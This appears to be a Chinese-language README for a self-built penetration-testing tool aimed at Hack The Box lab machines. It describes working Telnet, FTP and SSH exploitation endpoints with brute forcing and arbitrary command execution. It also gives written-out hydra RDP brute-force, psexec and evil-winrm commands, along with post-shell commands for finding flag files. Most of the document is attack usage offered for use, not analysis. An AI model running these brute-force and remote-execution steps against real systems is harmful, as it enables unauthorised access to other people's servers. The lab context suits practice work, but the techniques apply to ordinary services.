# 真实攻击能力说明 🔥

## ✅ 已实现的真实攻击（可以拿shell）

### 1. **Telnet (端口23)** - ✅ 完全可用
**文件**: `backend/telnet_exploit.py`, `backend/telnet_api.py`

**能力**:
- ✅ 真实登录认证
- ✅ 执行任意命令
- ✅ 获取flag
- ✅ 暴力破解

**使用方法**:
```python
# 直接利用
POST /api/telnet/exploit
{
  "host": "10.129.x.x",
  "username": "root",
  "password": "",
  "commands": ["cat flag.txt", "whoami"]
}

# 暴力破解
POST /api/telnet/brute-force
{
  "host": "10.129.x.x"
}
```

**HTB测试**: ✅ 已在Meow靶机上成功拿到flag

---

### 2. **FTP (端口21)** - ✅ 完全可用
**文件**: `backend/ftp_api.py`

**能力**:
- ✅ 真实登录认证（ftplib）
- ✅ 列出文件
- ✅ 下载文件
- ✅ 读取文件内容
- ✅ 暴力破解
- ✅ 匿名登录检测

**使用方法**:
```python
# 直接利用
POST /api/ftp/exploit
{
  "host": "10.129.x.x",
  "username": "anonymous",
  "password": ""
}

# 读取flag
POST /api/ftp/read
{
  "host": "10.129.x.x",
  "username": "anonymous",
  "password": "",
  "path": "/",
  "filename": "flag.txt"
}
```

---

### 3. **SSH (端口22)** - ✅ 需要paramiko
**文件**: `backend/real_exploits.py`, `backend/ssh_api.py`

**能力**:
- ✅ 真实登录认证（paramiko）
- ✅ 执行任意命令
- ✅ 获取交互式shell
- ✅ 暴力破解

**依赖**: `pip install paramiko`

**使用方法**:
```python
# 直接利用
POST /api/ssh/exploit
{
  "host": "10.129.x.x",
  "username": "root",
  "password": "password",
  "command": "cat /root/flag.txt"
}
```

---

## ⚠️ 部分实现（需要额外工具）

### 4. **SMB (端口445)** - ⚠️ 需要smbclient或impacket
**文件**: `backend/windows_services_api.py`

**当前能力**:
- ✅ 服务检测
- ⚠️ 真实认证（需要smbclient或impacket）
- ⚠️ 命令执行（需要psexec.py）

**安装方法**:
```bash
# 方法1: smbclient (Linux)
sudo apt-get install smbclient

# 方法2: impacket (跨平台)
pip install impacket
```

**使用方法**:
```bash
# 安装后可用
POST /api/windows/smb/exploit
{
  "host": "10.129.x.x",
  "port": 445
}

# 执行命令（需要impacket）
psexec.py administrator:password@10.129.x.x
```

---

### 5. **RDP (端口3389)** - ⚠️ 仅检测
**文件**: `backend/windows_services_api.py`

**当前能力**:
- ✅ 服务检测
- ❌ 真实认证（需要hydra或rdpy）

**建议工具**:
```bash
# 使用hydra暴力破解
hydra -l administrator -P passwords.txt rdp://10.129.x.x
```

---

### 6. **WinRM (端口5985)** - ⚠️ 仅检测
**文件**: `backend/windows_services_api.py`

**当前能力**:
- ✅ 服务检测
- ❌ 真实认证（需要evil-winrm或pywinrm）

**建议工具**:
```bash
# 使用evil-winrm
evil-winrm -i 10.129.x.x -u administrator -p password
```

---

## 📊 攻击能力总结

| 服务 | 端口 | 真实认证 | 命令执行 | 拿shell | 状态 |
|------|------|---------|---------|---------|------|
| **Telnet** | 23 | ✅ | ✅ | ✅ | **完全可用** |
| **FTP** | 21 | ✅ | ✅ (文件操作) | ⚠️ | **完全可用** |
| **SSH** | 22 | ✅ | ✅ | ✅ | **需要paramiko** |
| **SMB** | 445 | ⚠️ | ⚠️ | ⚠️ | **需要smbclient/impacket** |
| **RDP** | 3389 | ❌ | ❌ | ❌ | **仅检测** |
| **MSRPC** | 135 | ❌ | ❌ | ❌ | **仅检测** |
| **NetBIOS** | 139 | ❌ | ❌ | ❌ | **仅检测** |
| **WinRM** | 5985 | ❌ | ❌ | ❌ | **仅检测** |
| **MySQL** | 3306 | ✅ | ✅ | ⚠️ | **需要mysql-connector** |
| **PostgreSQL** | 5432 | ✅ | ✅ | ⚠️ | **需要psycopg2** |
| **MSSQL** | 1433 | ✅ | ✅ | ⚠️ | **需要pymssql** |

---

## 🎯 HTB推荐使用

### 对于HTB靶机，推荐使用：

1. **Telnet** - 最简单，直接可用
   - 示例靶机: Meow
   - 成功率: ⭐⭐⭐⭐⭐

2. **FTP** - 直接可用，可下载文件
   - 示例靶机: 很多靶机有FTP
   - 成功率: ⭐⭐⭐⭐⭐

3. **SSH** - 需要安装paramiko，但很强大
   - 安装: `pip install paramiko`
   - 成功率: ⭐⭐⭐⭐⭐

---

## 🔧 快速安装依赖

```bash
# 安装所有Python依赖
pip install paramiko impacket pymysql psycopg2-binary pymssql

# Linux额外安装
sudo apt-get install smbclient

# 测试工具
pip install hydra evil-winrm
```

---

## 💡 使用建议

### 1. 扫描阶段
- 使用端口扫描找到开放端口
- 识别服务版本

### 2. 攻击阶段
- **优先尝试**: Telnet (23), FTP (21)
- **次优**: SSH (22) - 需要paramiko
- **最后**: SMB/RDP/WinRM - 需要额外工具

### 3. 拿shell后
```bash
# Telnet/SSH
whoami
id
uname -a
cat /root/flag.txt
cat /home/*/flag.txt
find / -name flag.txt 2>/dev/null

# FTP
ls
get flag.txt
```

---

## ⚡ 快速测试

```bash
# 测试Telnet
curl -X POST http://localhost:5000/api/telnet/exploit \
  -H "Content-Type: application/json" \
  -d '{"host":"10.129.x.x","username":"root","password":"","commands":["cat flag.txt"]}'

# 测试FTP
curl -X POST http://localhost:5000/api/ftp/exploit \
  -H "Content-Type: application/json" \
  -d '{"host":"10.129.x.x","username":"anonymous","password":""}'
```

---

## 🎉 总结

**当前可以真正拿shell的服务**:
1. ✅ Telnet - 完全可用
2. ✅ FTP - 完全可用（文件操作）
3. ✅ SSH - 需要paramiko

**对于HTB，这3个服务已经足够应对大部分简单靶机！**
